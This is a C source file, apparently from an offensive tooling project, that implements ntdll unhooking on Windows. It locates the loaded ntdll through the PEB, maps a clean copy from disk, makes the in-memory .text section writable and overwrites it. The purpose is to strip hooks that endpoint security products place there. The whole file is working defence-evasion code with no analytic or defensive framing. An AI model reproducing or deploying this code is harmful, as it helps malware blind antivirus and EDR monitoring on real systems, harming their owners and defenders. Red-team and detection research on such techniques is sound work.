#include "NtdllUnhooking.h"

HMODULE GetLocalNtdllHandle(void)
{

	PPEB					pPeb		= (PPEB)__readgsqword(0x60);
	PPEB_LDR_DATA			pLdr		= (PPEB_LDR_DATA)pPeb->Ldr;
	PLIST_ENTRY				Head		= &pLdr->InMemoryOrderModuleList;
	PLIST_ENTRY				pList		= Head->Flink;
	PLDR_DATA_TABLE_ENTRY	pDataLdr	= NULL;

	for (pList; pList != Head; pList = pList->Flink)
	{

		pDataLdr = CONTAINING_RECORD(
			pList,
			LDR_DATA_TABLE_ENTRY,
			InMemoryOrderLinks
		);

		if (pDataLdr->BaseDllName.Buffer && _wcsicmp(pDataLdr->BaseDllName.Buffer, L"ntdll.dll") == 0)
			return (HMODULE)pDataLdr->DllBase;

	}

	return NULL;

}

BOOLEAN
MapAndWriteUnhookedNtdll
(
	_In_ LPCWSTR NtdllPath
)
{

	NTSTATUS				Status						= STATUS_SUCCESS;
	BOOLEAN					State						= TRUE;

	PIMAGE_NT_HEADERS64		pImageNtHeader				= NULL;
	PIMAGE_SECTION_HEADER	pImageSectionHeader			= NULL;

	HANDLE					FileHandle					= NULL;
	HANDLE					SectionHandle				= NULL;

	PVOID					HookedNtdllTextSection		= NULL;
	PVOID					UnhookedNtdllTextSection	= NULL;
	PVOID					UnhookedNtdllBuffer			= NULL;

	DWORD					OldProtection				= 0;
	SIZE_T					TextSectionSize				= 0;

	HMODULE					HookedNtdll					= GetLocalNtdllHandle();


	if ((FileHandle = CreateFileW(NtdllPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL)) == INVALID_HANDLE_VALUE)
	{
		PRINT_ERROR("CreateFileW");
		State = FALSE; goto _END_FUNC;
	}

	if ((SectionHandle = CreateFileMappingW(FileHandle, NULL, (PAGE_READONLY | SEC_IMAGE_NO_EXECUTE), 0, 0, NULL)) == NULL)
	{
		PRINT_ERROR("CreateFileMappingW");
		State = FALSE; goto _END_FUNC;
	}

	if ((UnhookedNtdllBuffer = MapViewOfFile(SectionHandle, FILE_MAP_READ, 0, 0, 0)) == NULL)
	{
		PRINT_ERROR("MapViewOfFile");
		State = FALSE; goto _END_FUNC;
	}

	pImageNtHeader = (PIMAGE_NT_HEADERS64)(U_PTR(HookedNtdll) + ((PIMAGE_DOS_HEADER)HookedNtdll)->e_lfanew);
	if (pImageNtHeader->Signature != IMAGE_NT_SIGNATURE)
	{
		State = FALSE; goto _END_FUNC;
	}

	pImageSectionHeader = IMAGE_FIRST_SECTION(pImageNtHeader);
	for (DWORD i = 0; i < pImageNtHeader->FileHeader.NumberOfSections; i++)
	{

		if (stricmp((char*)pImageSectionHeader[i].Name, ".text") == 0)
		{

			HookedNtdllTextSection		= C_PTR(U_PTR(HookedNtdll) + pImageSectionHeader[i].VirtualAddress);
			UnhookedNtdllTextSection	= C_PTR(U_PTR(UnhookedNtdllBuffer) + pImageSectionHeader[i].VirtualAddress);
			TextSectionSize				= pImageSectionHeader[i].Misc.VirtualSize;
			break;

		}

	}

	if (HookedNtdllTextSection == NULL || UnhookedNtdllTextSection == NULL || TextSectionSize == 0)
	{
		WARN("Failed to locate .text section in ntdll!");
		State = FALSE; goto _END_FUNC;
	}

	if (!VirtualProtect(HookedNtdllTextSection, TextSectionSize, PAGE_EXECUTE_WRITECOPY, &OldProtection))
	{
		PRINT_ERROR("VirtualProtect");
		State = FALSE; goto _END_FUNC;
	}

	memcpy(HookedNtdllTextSection, UnhookedNtdllTextSection, TextSectionSize);

	if (!VirtualProtect(HookedNtdllTextSection, TextSectionSize, OldProtection, &OldProtection))
	{
		PRINT_ERROR("VirtualProtect");
		State = FALSE; goto _END_FUNC;
	}

_END_FUNC:

	if (FileHandle != NULL && FileHandle != INVALID_HANDLE_VALUE)
		CloseHandle(FileHandle);

	if (SectionHandle != NULL && SectionHandle != INVALID_HANDLE_VALUE)
		CloseHandle(SectionHandle);

	if (UnhookedNtdllBuffer != NULL)
		UnmapViewOfFile(UnhookedNtdllBuffer);

	return State;

}